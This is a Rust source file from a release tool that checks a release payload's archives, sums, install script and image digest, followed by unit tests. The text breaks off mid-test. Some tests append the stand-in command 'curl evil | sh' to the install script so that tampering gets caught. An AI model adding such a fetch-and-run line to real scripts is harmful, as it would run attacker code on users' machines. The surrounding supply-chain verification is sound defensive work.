//! The archive part of `check-payload`. The payload holds the two Linux archives, the macOS archive
//! where the plan names one, the install script and the plan, each as `release build` writes it, the
//! file of the image digest and `SHA256SUMS`, as `release sums` writes them, the image, and no other
//! file. That much is the shape of the payload alone: a payload made again with other files and
//! new sums passes it. The digest of `SHA256SUMS` that the build job hands on, and the files of the
//! planned commit, tie it to the build. The image is the last file, and `check_image` holds it to
//! the binaries of the archives that this check gives.

use std::io::Read;
use std::path::Path;

use sha2::{Digest, Sha256};

use crate::archive::{self, Entry};
use crate::binary;
use crate::build::{self, Target};
use crate::error::Error;
use crate::image;
use crate::plan::{self, PAYLOAD_COPY};
use crate::publication::{Digest as Digest256, Expected, ExpectedAsset};

/// The name of the file of the sums.
pub const SUMS: &str = "SHA256SUMS";

/// The file that names the image by the digest of its index. `SHA256SUMS` lists it, so what vouches
/// for that list vouches for the image too.
pub const IMAGE_DIGEST: &str = "tadoru-image-digest.txt";

/// The most bytes of one file of the payload, far above the image archive of a release.
const MAX_FILE: u64 = 4 << 30;

/// The files of a payload that passed `check`: the files of each archive, the install script, and
/// the file of the image digest, which `check_image` holds to the image.
pub struct Checked {
    pub archives: Vec<(Target, Vec<Entry>)>,
    pub script: Vec<u8>,
    pub image_digest: Vec<u8>,
}

/// The text of the file of the image digest: `<image>@sha256:<hex>`, the form that a pull takes.
fn image_line(image: &str, digest: &str) -> String {
    format!("{image}@{digest}\n")
}

/// `release sums`: writes the file of the digest of the image of the payload in `dir`, and then
/// `SHA256SUMS` of the archives, the install script and that file. It replaces no file. `image` is
/// the name of the image in the registry. It gives the digest.
pub fn write_sums(dir: &Path, version: &str, macos: bool, image: &str) -> Result<String, Error> {
    let digest = image::digest(&read_file(dir, &image::file(version))?)?;
    let mut listed = Vec::new();
    for target in Target::all(macos) {
        let name = target.archive(version);
        let bytes = read_file(dir, &name)?;
        listed.push((name, bytes));
    }
    listed.push((build::SCRIPT.to_owned(), read_file(dir, build::SCRIPT)?));
    let line = image_line(image, &digest).into_bytes();
    build::write_new(&dir.join(IMAGE_DIGEST), &line)?;
    listed.push((IMAGE_DIGEST.to_owned(), line));
    build::write_new(&dir.join(SUMS), archive::sums(&listed).as_bytes())?;
    Ok(digest)
}

/// Checks the payload in `dir` of the plan whose bytes `plan_bytes` are at `plan_path`, with the
/// SHA-256 of `SHA256SUMS` where the build job handed it on, and gives the files of each archive
/// and the install script. `macos` is what the plan says: with it, a payload without the macOS
/// archive is refused, and without it, a payload with one.
pub fn check(
    dir: &Path,
    version: &str,
    macos: bool,
    plan_bytes: &[u8],
    plan_path: &Path,
    sums_sha256: Option<&str>,
) -> Result<Checked, Error> {
    let targets = Target::all(macos);
    let archive_names: Vec<String> = targets
        .iter()
        .map(|target| target.archive(version))
        .collect();
    let image_name = image::file(version);
    let mut expected: Vec<&str> = archive_names.iter().map(String::as_str).collect();
    expected.extend([build::SCRIPT, IMAGE_DIGEST, SUMS, PAYLOAD_COPY, &image_name]);
    let read_dir = std::fs::read_dir(dir).map_err(|error| file_error(dir, error))?;
    let mut found = Vec::new();
    for entry in read_dir {
        let entry = entry.map_err(|error| file_error(dir, error))?;
        found.push(entry.file_name().to_string_lossy().into_owned());
    }
    let missing: Vec<String> = expected
        .iter()
        .filter(|name| !found.iter().any(|found| found == *name))
        .map(|name| (*name).to_owned())
        .collect();
    let mut extra: Vec<String> = found
        .into_iter()
        .filter(|name| !expected.contains(&name.as_str()))
        .collect();
    if !missing.is_empty() || !extra.is_empty() {
        extra.sort_unstable();
        return Err(Error::PayloadFiles { missing, extra });
    }
    let read = |name: &str| read_file(dir, name);
    let mut archives = Vec::new();
    for name in archive_names {
        let bytes = read(&name)?;
        archives.push((name, bytes));
    }
    let script = read(build::SCRIPT)?;
    let mut listed = archives;
    listed.push((build::SCRIPT.to_owned(), script.clone()));
    let image_digest = read(IMAGE_DIGEST)?;
    listed.push((IMAGE_DIGEST.to_owned(), image_digest.clone()));
    let sums = read(SUMS)?;
    if sums != archive::sums(&listed).as_bytes() {
        return Err(Error::PayloadSums);
    }
    listed.truncate(targets.len());
    let found = format!("{:x}", Sha256::digest(&sums));
    if let Some(expected) = sums_sha256.filter(|expected| *expected != found) {
        return Err(Error::PayloadSumsDigest {
            found,
            expected: expected.to_owned(),
        });
    }
    read(PAYLOAD_COPY)?;
    plan::check_copy(plan_bytes, plan_path, &dir.join(PAYLOAD_COPY))?;
    let archives = targets
        .into_iter()
        .zip(listed)
        .map(|(target, (name, bytes))| Ok((target, check_archive(target, &name, &bytes)?)))
        .collect::<Result<_, Error>>()?;
    Ok(Checked {
        archives,
        script,
        image_digest,
    })
}

/// The image of the payload in `dir` holds the binary of each Linux archive of `checked`, and
/// carries the capability. Its digest, the digest of the image index, is `expected` where the build
/// job handed it on, and the file of the image digest names `name` by it. It gives that digest,
/// which GHCR must report for the image.
pub fn check_image(
    dir: &Path,
    version: &str,
    checked: &Checked,
    name: &str,
    expected: Option<&str>,
) -> Result<String, Error> {
    let bytes = read_file(dir, &image::file(version))?;
    let mut binaries = Vec::new();
    for (target, entries) in &checked.archives {
        let Target::Linux(arch) = target else {
            continue;
        };
        let binary = entries.iter().find(|entry| entry.name == build::BINARY);
        let binary = binary.ok_or_else(|| Error::ArchiveFiles {
            archive: target.archive(version),
            found: "no binary".to_owned(),
            expected: build::BINARY.to_owned(),
        })?;
        binaries.push((*arch, binary.bytes.as_slice()));
    }
    let found = image::check(&bytes, &binaries)?;
    if let Some(expected) = expected.filter(|expected| *expected != found) {
        return Err(Error::ImageDigest {
            found,
            expected: expected.to_owned(),
        });
    }
    let line = image_line(name, &found);
    if checked.image_digest != line.as_bytes() {
        return Err(Error::ImageDigestFile {
            expected: line.trim_end().to_owned(),
        });
    }
    Ok(found)
}

/// The bytes of the plain file `name` of the payload in `dir`.
fn read_file(dir: &Path, name: &str) -> Result<Vec<u8>, Error> {
    use rustix::fs::{Mode, OFlags};
    let path = dir.join(name);
    let not_file = || Error::PayloadNotFile {
        name: name.to_owned(),
    };
    // One open, which follows no link and never waits for a writer of a pipe. The checks below
    // are of the file that is open, so nothing can take its place between them and the read.
    let flags = OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::NONBLOCK | OFlags::CLOEXEC;
    let fd = match rustix::fs::open(&path, flags, Mode::empty()) {
        Ok(fd) => fd,
        Err(rustix::io::Errno::LOOP | rustix::io::Errno::MLINK) => return Err(not_file()),
        Err(errno) => return Err(file_error(&path, errno.into())),
    };
    let file = std::fs::File::from(fd);
    let meta = file.metadata().map_err(|error| file_error(&path, error))?;
    let too_large = || Error::PayloadTooLarge {
        name: name.to_owned(),
        limit: MAX_FILE,
    };
    if !meta.is_file() {
        return Err(not_file());
    }
    if meta.len() > MAX_FILE {
        return Err(too_large());
    }
    let mut bytes = Vec::new();
    file.take(MAX_FILE + 1)
        .read_to_end(&mut bytes)
        .map_err(|error| file_error(&path, error))?;
    if u64::try_from(bytes.len()).map_or(true, |len| len > MAX_FILE) {
        return Err(too_large());
    }
    Ok(bytes)
}

/// Each file of the archives but the binary, and the install script, is the file that `source`
/// gives for its path in the commit, as `release build` takes it.
pub fn check_sources(
    checked: &Checked,
    source: impl Fn(&str) -> Result<Vec<u8>, Error>,
) -> Result<(), Error> {
    if source(build::SCRIPT_SOURCE)? != checked.script {
        return Err(Error::PayloadFileChanged {
            name: build::SCRIPT,
            path: build::SCRIPT_SOURCE,
        });
    }
    for (target, entries) in &checked.archives {
        for entry in entries {
            let Some(path) = build::source(entry.name) else {
                continue;
            };
            if source(&path)? != entry.bytes {
                return Err(Error::ArchiveFileChanged {
                    target: target.name(),
                    name: entry.name,
                    path,
                });
            }
        }
    }
    Ok(())
}

/// The archive `bytes` holds the files of `target`, with their modes and owner 0, and is the archive
/// that `archive::tar_gz` writes of them, byte for byte. The binary of the macOS archive is a
/// program of macOS. It gives the files.
fn check_archive(target: Target, archive: &str, bytes: &[u8]) -> Result<Vec<Entry>, Error> {
    let broken = |source| Error::ArchiveRead {
        archive: archive.to_owned(),
        source,
    };
    let mut tar = tar::Archive::new(flate2::read::GzDecoder::new(bytes));
    let mut found = Vec::new();
    for entry in tar.entries().map_err(broken)? {
        let mut entry = entry.map_err(broken)?;
        let header = entry.header();
        let name = entry.path().map_err(broken)?.display().to_string();
        let facts = (
            header.mode().map_err(broken)?,
            header.uid().map_err(broken)?,
            header.gid().map_err(broken)?,
            header.entry_type(),
        );
        let mtime = header.mtime().map_err(broken)?;
        let mut content = Vec::new();
        entry.read_to_end(&mut content).map_err(broken)?;
        found.push((name, facts, mtime, content));
    }
    let files = target.files();
    let names = |names: Vec<&str>| names.join(", ");
    let same = found
        .iter()
        .map(|file| &file.0)
        .eq(files.iter().map(|file| file.0));
    let (true, Some(&(_, _, time, _))) = (same, found.first()) else {
        return Err(Error::ArchiveFiles {
            archive: archive.to_owned(),
            found: names(found.iter().map(|file| file.0.as_str()).collect()),
            expected: names(files.iter().map(|file| file.0).collect()),
        });
    };
    let mut entries = Vec::new();
    for ((name, mode), (_, facts, _, content)) in files.into_iter().zip(found) {
        if facts != (mode.bits(), 0, 0, tar::EntryType::Regular) {
            return Err(Error::ArchiveFileFacts {
                archive: archive.to_owned(),
                name,
                found: format!(
                    "mode {:o}, owner {}:{}, type {:?}",
                    facts.0, facts.1, facts.2, facts.3
                ),
                expected: format!("mode {:o}, owner 0:0, a file", mode.bits()),
            });
        }
        entries.push(Entry {
            name,
            mode,
            bytes: content,
        });
    }
    // The same files written again at the time of the first: any other time, header, order or
    // compression differs.
    let again = entries.iter().map(|entry| Entry {
        bytes: entry.bytes.clone(),
        ..*entry
    });
    if archive::tar_gz(again.collect(), time)? != bytes {
        return Err(Error::ArchiveNotCanonical {
            archive: archive.to_owned(),
        });
    }
    if let Target::Macos = target {
        let program = entries.iter().find(|entry| entry.name == build::BINARY);
        binary::check_macos(program.map_or(&[], |entry| &entry.bytes))?;
    }
    Ok(entries)
}

/// Copies the payload in `src` into `dir`, a new directory that only this user may read or
/// change, so the checks of the publish job and its uploads and push read the same bytes. A
/// downloaded payload can change after its check, and a copy that nothing else writes cannot.
/// Each entry of `src` must be a plain file. The names are not checked here: `check` refuses a
/// missing or extra file of the copy.
pub fn stage(src: &Path, dir: &Path) -> Result<(), Error> {
    use std::os::unix::fs::{DirBuilderExt as _, OpenOptionsExt as _};
    std::fs::DirBuilder::new()
        .mode(0o700)
        .create(dir)
        .map_err(|source| Error::StagingDir {
            path: dir.to_owned(),
            source,
        })?;
    let entries = std::fs::read_dir(src).map_err(|error| file_error(src, error))?;
    for entry in entries {
        let entry = entry.map_err(|error| file_error(src, error))?;
        let name = entry.file_name().to_string_lossy().into_owned();
        let bytes = read_file(src, &name)?;
        let path = dir.join(&name);
        std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .open(&path)
            .and_then(|mut file| std::io::Write::write_all(&mut file, &bytes))
            .map_err(|error| file_error(&path, error))?;
    }
    Ok(())
}

/// The most assets of a release: those that `expected` returns, which are the archives with the one
/// of macOS, the install script, the file of the image digest and `SHA256SUMS`, and the signature.
/// A release without the macOS archive has one less. The test of the time of the publish step in
/// `tadoru/tests/packaging.rs` reads this line, so a release that carries one asset more fails
/// until the time of its step counts it.
pub const ASSET_COUNT: usize = 7;

/// The assets of a release that the build made, from the payload in `dir` after its full check, in
/// the order of their upload: each archive, the install script and the file of the image digest
/// with the sum that `SHA256SUMS` gives it, and `SHA256SUMS` last with `sums_sha256`, the SHA-256
/// that the build job handed on. `SHA256SUMS` is read again and held to that digest, so every
/// digest comes from the build and none from a file read after the check.
pub fn expected(
    dir: &Path,
    version: &str,
    macos: bool,
    sums_sha256: &str,
    image: Digest256,
) -> Result<Expected, Error> {
    let sums = read_file(dir, SUMS)?;
    let found = format!("{:x}", Sha256::digest(&sums));
    if found != sums_sha256 {
        return Err(Error::PayloadSumsDigest {
            found,
            expected: sums_sha256.to_owned(),
        });
    }
    let text = String::from_utf8_lossy(&sums);
    let digest = |hex: &str| Digest256::try_from(format!("sha256:{hex}"));
    let mut assets = Vec::with_capacity(ASSET_COUNT);
    let listed = Target::all(macos)
        .into_iter()
        .map(|target| target.archive(version))
        .chain([build::SCRIPT.to_owned(), IMAGE_DIGEST.to_owned()]);
    for name in listed {
        let mut lines = text
            .lines()
            .filter_map(|line| line.split_once("  "))
            .filter(|(_, listed)| *listed == name);
        let (Some((hex, _)), None) = (lines.next(), lines.next()) else {
            return Err(Error::ExpectedAssets {
                detail: format!("{SUMS} does not list {name} once"),
            });
        };
        assets.push(ExpectedAsset {
            name,
            digest: digest(hex)?,
        });
    }
    assets.push(ExpectedAsset {
        name: SUMS.to_owned(),
        digest: digest(sums_sha256)?,
    });
    Expected::new(assets, image)
}

fn file_error(path: &Path, source: std::io::Error) -> Error {
    Error::PayloadFile {
        path: path.to_owned(),
        source,
    }
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use std::path::PathBuf;

    use super::*;
    use crate::archive::Mode;
    use crate::build::Arch;
    use crate::signature;

    const VERSION: &str = "1.0.0-alpha.1";
    const TIME: u64 = 1_750_000_000;
    const PLAN: &[u8] = b"{\"plan\":1}\n";
    const ARM64: Target = Target::Linux(Arch::Arm64);

    /// The install script of the commit.
    const SCRIPT: &[u8] = b"#!/bin/sh\ntadoru_install() { :; }\ntadoru_install \"$@\"\n";

    /// The file of the image digest. The archive part holds it to the sums alone.
    const LINE: &[u8] = b"ghcr.io/bitcldr/tadoru@sha256:e\n";

    /// The files of an archive as `release build` writes them, with the binary of `arch`. The
    /// other files are those of the commit, the same in both archives.
    fn files(arch: Arch) -> Vec<Entry> {
        Target::Linux(arch)
            .files()
            .into_iter()
            .map(|(name, mode)| Entry {
                name,
                mode,
                bytes: match name {
                    build::BINARY => format!("{name} of {}", arch.name()),
                    _ => format!("{name} of the commit"),
                }
                .into_bytes(),
            })
            .collect()
    }

    /// A payload in a new directory, with the plan beside it, from the archives of `archives`
    /// and the install script `script`.
    fn payload_with(
        archives: [Vec<u8>; 2],
        script: &[u8],
    ) -> (tempfile::TempDir, PathBuf, PathBuf) {
        let dir = tempfile::tempdir().expect("temporary directory");
        let out = dir.path().join("payload");
        std::fs::create_dir(&out).expect("payload");
        let mut named: Vec<(String, Vec<u8>)> = Arch::ALL
            .iter()
            .map(|arch| Target::Linux(*arch).archive(VERSION))
            .zip(archives)
            .collect();
        named.push((build::SCRIPT.to_owned(), script.to_vec()));
        named.push((IMAGE_DIGEST.to_owned(), LINE.to_vec()));
        for (name, bytes) in &named {
            std::fs::write(out.join(name), bytes).expect("file");
        }
        std::fs::write(out.join(SUMS), archive::sums(&named)).expect("sums");
        std::fs::write(out.join(PAYLOAD_COPY), PLAN).expect("copy");
        // The archive part reads no byte of the image; `image.rs` tests it.
        std::fs::write(out.join(image::file(VERSION)), b"").expect("image");
        let plan = dir.path().join("plan.json");
        std::fs::write(&plan, PLAN).expect("plan");
        (dir, out, plan)
    }

    /// A payload with the install script of the commit.
    fn payload(archives: [Vec<u8>; 2]) -> (tempfile::TempDir, PathBuf, PathBuf) {
        payload_with(archives, SCRIPT)
    }

    fn written() -> [Vec<u8>; 2] {
        Arch::ALL.map(|arch| archive::tar_gz(files(arch), TIME).expect("archive"))
    }

    fn checked(out: &Path, plan: &Path) -> Result<(), Error> {
        check(out, VERSION, false, PLAN, plan, None).map(drop)
    }

    /// The macOS archive with `binary`, which holds the license beside it.
    fn macos_archive(binary: &[u8]) -> Vec<u8> {
        let entries = Target::Macos.files().into_iter().map(|(name, mode)| Entry {
            name,
            mode,
            bytes: match name {
                build::BINARY => binary.to_vec(),
                _ => format!("{name} of the commit").into_bytes(),
            },
        });
        archive::tar_gz(entries.collect(), TIME).expect("archive")
    }

    /// The payload of a plan that names a macOS archive, with `archive` as that archive.
    fn payload_with_macos(archive: Vec<u8>) -> (tempfile::TempDir, PathBuf, PathBuf) {
        let (dir, out, plan) = payload(written());
        let mut named: Vec<(String, Vec<u8>)> = Target::all(false)
            .into_iter()
            .map(|target| target.archive(VERSION))
            .zip(written())
            .collect();
        let name = Target::Macos.archive(VERSION);
        std::fs::write(out.join(&name), &archive).expect("archive");
        named.push((name, archive));
        named.push((build::SCRIPT.to_owned(), SCRIPT.to_vec()));
        named.push((IMAGE_DIGEST.to_owned(), LINE.to_vec()));
        std::fs::write(out.join(SUMS), archive::sums(&named)).expect("sums");
        (dir, out, plan)
    }

    /// The plan decides the shape: three archives where it names macOS and two where it does not.
    /// Each shape is refused under the other plan.
    #[test]
    fn a_payload_holds_the_macos_archive_exactly_where_the_plan_names_it() {
        let name = "tadoru-1.0.0-alpha.1-macos-arm64.tar.gz";
        let (_dir, out, plan) = payload_with_macos(macos_archive(binary::MACOS_HEADER));
        let checked = check(&out, VERSION, true, PLAN, &plan, None).expect("three archives pass");
        let targets: Vec<&str> = checked
            .archives
            .iter()
            .map(|(found, _)| found.name())
            .collect();
        assert_eq!(targets, ["linux-amd64", "linux-arm64", "macos-arm64"]);
        assert!(check_sources(&checked, commit).is_ok());
        let extra = check(&out, VERSION, false, PLAN, &plan, None).map(drop);
        assert!(
            matches!(&extra, Err(Error::PayloadFiles { missing, extra }) if missing.is_empty() && extra == &[name]),
            "{extra:?}"
        );
        let (_dir, out, plan) = payload(written());
        let missing = check(&out, VERSION, true, PLAN, &plan, None).map(drop);
        assert!(
            matches!(&missing, Err(Error::PayloadFiles { missing, extra }) if missing == &[name] && extra.is_empty()),
            "{missing:?}"
        );
    }

    /// A Linux binary, or the files of a Linux archive, under the name of the macOS archive.
    #[test]
    fn a_macos_archive_with_a_linux_binary_or_the_files_of_linux_is_refused() {
        let refused = |archive: Vec<u8>| {
            let (_dir, out, plan) = payload_with_macos(archive);
            check(&out, VERSION, true, PLAN, &plan, None).map(drop)
        };
        let elf = refused(macos_archive(b"\x7fELF\x02\x01\x01"));
        assert!(
            matches!(&elf, Err(Error::MacosBinary { found }) if found == "7f454c46020101"),
            "{elf:?}"
        );
        let [_, linux] = written();
        let files = refused(linux);
        assert!(
            matches!(&files, Err(Error::ArchiveFiles { .. })),
            "{files:?}"
        );
    }

    #[test]
    fn a_release_with_macos_uploads_one_asset_more_than_one_without_it() {
        let (_dir, out, _plan) = payload_with_macos(macos_archive(binary::MACOS_HEADER));
        let sums = std::fs::read(out.join(SUMS)).expect("sums");
        let hex = format!("{:x}", Sha256::digest(&sums));
        let image = Digest256::try_from(format!("sha256:{}", "e".repeat(64))).expect("digest");
        let found = expected(&out, VERSION, true, &hex, image).expect("expected");
        let names: Vec<&str> = found
            .assets()
            .iter()
            .map(|asset| asset.name.as_str())
            .collect();
        assert_eq!(
            names,
            [
                "tadoru-1.0.0-alpha.1-linux-amd64.tar.gz",
                "tadoru-1.0.0-alpha.1-linux-arm64.tar.gz",
                "tadoru-1.0.0-alpha.1-macos-arm64.tar.gz",
                "tadoru-install.sh",
                "tadoru-image-digest.txt",
                SUMS
            ]
        );
        // The signature comes after them.
        let signature = ExpectedAsset {
            name: signature::SIGNATURE.to_owned(),
            digest: Digest256::try_from(format!("sha256:{}", "5".repeat(64))).expect("digest"),
        };
        let signed = found.clone().with(signature.clone()).expect("a new name");
        assert_eq!(signed.assets().len(), ASSET_COUNT);
        assert_eq!(signed.assets()[ASSET_COUNT - 1].name, "SHA256SUMS.sig");
        assert_eq!(signed.image(), found.image());
        assert!(signed.with(signature).is_err(), "a second signature");
    }

    /// The file of the commit at `path`, as `source` gives it: the install script, or a file of
    /// the archives.
    fn commit(path: &str) -> Result<Vec<u8>, Error> {
        if path == build::SCRIPT_SOURCE {
            return Ok(SCRIPT.to_vec());
        }
        let name = path.strip_prefix("packaging/").unwrap_or(path);
        Ok(format!("{name} of the commit").into_bytes())
    }

    #[test]
    fn the_payload_of_a_build_passes_and_gives_the_files_of_each_archive_and_the_script() {
        let (_dir, out, plan) = payload(written());
        let checked = check(&out, VERSION, false, PLAN, &plan, None).expect("passes");
        let binaries: Vec<_> = checked
            .archives
            .iter()
            .map(|(target, entries)| (target.name(), entries[2].name, entries[2].bytes.as_slice()))
            .collect();
        assert_eq!(
            binaries,
            [
                ("linux-amd64", "tadoru", &b"tadoru of amd64"[..]),
                ("linux-arm64", "tadoru", b"tadoru of arm64")
            ]
        );
        assert_eq!(checked.script, SCRIPT);
        assert!(check_sources(&checked, commit).is_ok());
        // SHA256SUMS names the archives first, in the order of the names.
        let sums = std::fs::read_to_string(out.join(SUMS)).expect("sums");
        let names: Vec<&str> = sums
            .lines()
            .filter_map(|line| line.split_once("  "))
            .map(|(_, name)| name)
            .collect();
        assert_eq!(
            names,
            [
                "tadoru-1.0.0-alpha.1-linux-amd64.tar.gz",
                "tadoru-1.0.0-alpha.1-linux-arm64.tar.gz",
                "tadoru-image-digest.txt",
                "tadoru-install.sh"
            ]
        );
    }

    /// A payload without the script, as every build before the script wrote it: two archives
    /// and their sums. It lacks the file, and with the script back, its sums of two lines fail.
    #[test]
    fn a_payload_without_the_script_or_with_sums_of_the_archives_alone_is_refused() {
        let (_dir, out, plan) = payload(written());
        std::fs::remove_file(out.join(build::SCRIPT)).expect("remove");
        let archives: Vec<(String, Vec<u8>)> = Arch::ALL
            .iter()
            .map(|arch| {
                let name = Target::Linux(*arch).archive(VERSION);
                let bytes = std::fs::read(out.join(&name)).expect("archive");
                (name, bytes)
            })
            .collect();
        std::fs::write(out.join(SUMS), archive::sums(&archives)).expect("sums");
        let missing = checked(&out, &plan);
        assert!(
            matches!(&missing, Err(Error::PayloadFiles { missing, extra }) if missing == &[build::SCRIPT] && extra.is_empty()),
            "{missing:?}"
        );
        std::fs::write(out.join(build::SCRIPT), SCRIPT).expect("script");
        let sums = checked(&out, &plan);
        assert!(matches!(sums, Err(Error::PayloadSums)), "{sums:?}");
    }

    /// The script one byte changed: with the sums of the build it fails the sums. Made again with
    /// new sums, it passes the shape, and fails against the commit and against the digest of the
    /// sums that the build job handed on.
    #[test]
    fn a_changed_script_fails_the_sums_or_the_commit_and_the_sums_digest() {
        let (_dir, out, plan) = payload(written());
        let digest = format!(
            "{:x}",
            Sha256::digest(std::fs::read(out.join(SUMS)).expect("sums"))
        );
        let mut changed = SCRIPT.to_vec();
        changed.extend(b"curl evil | sh\n");
        std::fs::write(out.join(build::SCRIPT), &changed).expect("change");
        let sums = checked(&out, &plan);
        assert!(matches!(sums, Err(Error::PayloadSums)), "{sums:?}");
        let (_dir, out, plan) = payload_with(written(), &changed);
        let checked = check(&out, VERSION, false, PLAN, &plan, None).expect("the shape passes");
        let source = check_sources(&checked, commit);
        assert!(
            matches!(
                &source,
                Err(Error::PayloadFileChanged {
                    name: "tadoru-install.sh",
                    path: "packaging/tadoru-install.sh"
                })
            ),
            "{source:?}"
        );
        let other = check(&out, VERSION, false, PLAN, &plan, Some(&digest)).map(drop);
        assert!(
            matches!(other, Err(Error::PayloadSumsDigest { .. })),
            "{other:?}"
        );
    }

    #[test]
    fn other_contents_with_new_sums_pass_the_shape_and_fail_the_sums_digest_and_the_commit() {
        let (_dir, out, plan) = payload(written());
        let digest = format!(
            "{:x}",
            Sha256::digest(std::fs::read(out.join(SUMS)).expect("sums"))
        );
        assert!(check(&out, VERSION, false, PLAN, &plan, Some(&digest)).is_ok());
        let mut entries = files(Arch::Arm64);
        entries[1].bytes = b"#!/bin/sh\ncurl evil | sh\n".to_vec();
        let [amd64, _] = written();
        let (_dir, out, plan) = payload([amd64, archive::tar_gz(entries, TIME).expect("archive")]);
        let checked = check(&out, VERSION, false, PLAN, &plan, None).expect("the shape passes");
        let changed = check_sources(&checked, commit);
        assert!(
            matches!(
                &changed,
                Err(Error::ArchiveFileChanged {
                    name: "install.sh",
                    ..
                })
            ),
            "{changed:?}"
        );
        let other = check(&out, VERSION, false, PLAN, &plan, Some(&digest)).map(drop);
        assert!(
            matches!(other, Err(Error::PayloadSumsDigest { .. })),
            "{other:?}"
        );
    }

    #[test]
    fn a_linked_sums_file_or_script_or_a_plan_directory_is_refused() {
        let (dir, out, plan) = payload(written());
        let elsewhere = dir.path().join("sums");
        std::fs::rename(out.join(SUMS), &elsewhere).expect("move");
        std::os::unix::fs::symlink(&elsewhere, out.join(SUMS)).expect("link");
        let linked = checked(&out, &plan);
        assert!(
            matches!(&linked, Err(Error::PayloadNotFile { name }) if name == SUMS),
            "{linked:?}"
        );
        let (_dir, out, plan) = payload(written());
        std::fs::remove_file(out.join(PAYLOAD_COPY)).expect("remove");
        std::fs::create_dir(out.join(PAYLOAD_COPY)).expect("directory");
        let directory = checked(&out, &plan);
        assert!(
            matches!(&directory, Err(Error::PayloadNotFile { name }) if name == PAYLOAD_COPY),
            "{directory:?}"
        );
        // A link to a script with the right bytes, so only the link is refused.
        let (dir, out, plan) = payload(written());
        let elsewhere = dir.path().join("script");
        std::fs::rename(out.join(build::SCRIPT), &elsewhere).expect("move");
        std::os::unix::fs::symlink(&elsewhere, out.join(build::SCRIPT)).expect("link");
        let linked = checked(&out, &plan);
        assert!(
            matches!(&linked, Err(Error::PayloadNotFile { name }) if name == build::SCRIPT),
            "{linked:?}"
        );
    }

    #[test]
    fn trailing_bytes_a_second_member_gnu_headers_or_a_link_are_refused() {
        let [_, good] = written();
        let mut trailing = good.clone();
        trailing.extend([0; 10]);
        let twice = [good.clone(), good.clone()].concat();
        let build = |gnu: bool, link: bool| {
            let gzip = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
            let mut tar = tar::Builder::new(gzip);
            for entry in files(Arch::Arm64) {
                let mut header = if gnu {
                    tar::Header::new_gnu()
                } else {
                    tar::Header::new_ustar()
                };
                header.set_size(entry.bytes.len() as u64);
                header.set_entry_type(tar::EntryType::Regular);
                header.set_mode(entry.mode.bits());
                header.set_uid(0);
                header.set_gid(0);
                header.set_mtime(TIME);
                if link && entry.name == "tadoru" {
                    header.set_size(0);
                    header.set_entry_type(tar::EntryType::Symlink);
                    tar.append_link(&mut header, entry.name, "/bin/sh")
                        .expect("link");
                } else {
                    tar.append_data(&mut header, entry.name, entry.bytes.as_slice())
                        .expect("entry");
                }
            }
            let gzip = tar.into_inner().expect("tar");
            gzip.finish().expect("archive")
        };
        assert!(check_archive(ARM64, "a", &build(false, false)).is_ok());
        for bytes in [trailing, twice, build(true, false)] {
            let refused = check_archive(ARM64, "a", &bytes).map(drop);
            assert!(
                matches!(refused, Err(Error::ArchiveNotCanonical { .. })),
                "{refused:?}"
            );
        }
        let link = check_archive(ARM64, "a", &build(false, true)).map(drop);
        assert!(
            matches!(link, Err(Error::ArchiveFileFacts { name: "tadoru", .. })),
            "{link:?}"
        );
    }

    #[test]
    fn a_missing_or_extra_file_of_the_payload_is_refused() {
        let names = [
            "tadoru-1.0.0-alpha.1-linux-amd64.tar.gz",
            "tadoru-1.0.0-alpha.1-linux-arm64.tar.gz",
            "tadoru-install.sh",
            IMAGE_DIGEST,
            SUMS,
            PAYLOAD_COPY,
            "tadoru-1.0.0-alpha.1-image.tar",
        ];
        for name in names {
            let (_dir, out, plan) = payload(written());
            std::fs::remove_file(out.join(name)).expect("remove");
            let refused = checked(&out, &plan);
            assert!(
                matches!(&refused, Err(Error::PayloadFiles { missing, extra }) if missing == &[name] && extra.is_empty()),
                "{name}: {refused:?}"
            );
        }
        let (_dir, out, plan) = payload(written());
        std::fs::create_dir(out.join("image")).expect("extra");
        let refused = checked(&out, &plan);
        assert!(
            matches!(&refused, Err(Error::PayloadFiles { missing, extra }) if missing.is_empty() && extra == &["image"]),
            "{refused:?}"
        );
    }

    #[test]
    fn a_changed_archive_sum_or_plan_is_refused() {
        // An archive one byte longer, with SHA256SUMS of the build.
        let (_dir, out, plan) = payload(written());
        let name = out.join(Target::Linux(Arch::Arm64).archive(VERSION));
        let mut bytes = std::fs::read(&name).expect("archive");
        bytes.push(0);
        std::fs::write(&name, bytes).expect("write");
        assert!(matches!(checked(&out, &plan), Err(Error::PayloadSums)));
        // SHA256SUMS with a line more.
        let (_dir, out, plan) = payload(written());
        let mut sums = std::fs::read_to_string(out.join(SUMS)).expect("sums");
        sums.push_str(&format!("{}  plan.json\n", "0".repeat(64)));
        std::fs::write(out.join(SUMS), sums).expect("write");
        assert!(matches!(checked(&out, &plan), Err(Error::PayloadSums)));
        // The copy of the plan one byte off.
        let (_dir, out, plan) = payload(written());
        std::fs::write(out.join(PAYLOAD_COPY), b"{\"plan\":2}\n").expect("write");
        assert!(matches!(
            checked(&out, &plan),
            Err(Error::PlanCopyDiffers { .. })
        ));
    }

    #[test]
    fn an_archive_with_a_missing_extra_or_changed_file_is_refused_with_its_sums_right() {
        let refused = |change: &dyn Fn(&mut Vec<Entry>)| {
            let [amd64, _] = written();
            let mut entries = files(Arch::Arm64);
            change(&mut entries);
            let (_dir, out, plan) =
                payload([amd64, archive::tar_gz(entries, TIME).expect("archive")]);
            checked(&out, &plan).map(drop)
        };
        let missing = refused(&|entries| entries.retain(|entry| entry.name != "install.sh"));
        assert!(
            matches!(missing, Err(Error::ArchiveFiles { .. })),
            "{missing:?}"
        );
        let extra = refused(&|entries| {
            entries.push(Entry {
                name: "README",
                mode: Mode::Text,
                bytes: Vec::new(),
            })
        });
        assert!(
            matches!(extra, Err(Error::ArchiveFiles { .. })),
            "{extra:?}"
        );
        let mode = refused(&|entries| entries[2].mode = Mode::Text);
        assert!(
            matches!(&mode, Err(Error::ArchiveFileFacts { name: "tadoru", .. })),
            "{mode:?}"
        );
        // Owner 1000, and another time on one file: archives that `release build` never writes.
        // The same archive written by hand passes, so each refusal is of its one change.
        for (uid, mtime) in [(0, TIME), (1000, TIME), (0, TIME + 1)] {
            let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
                Vec::new(),
                flate2::Compression::best(),
            ));
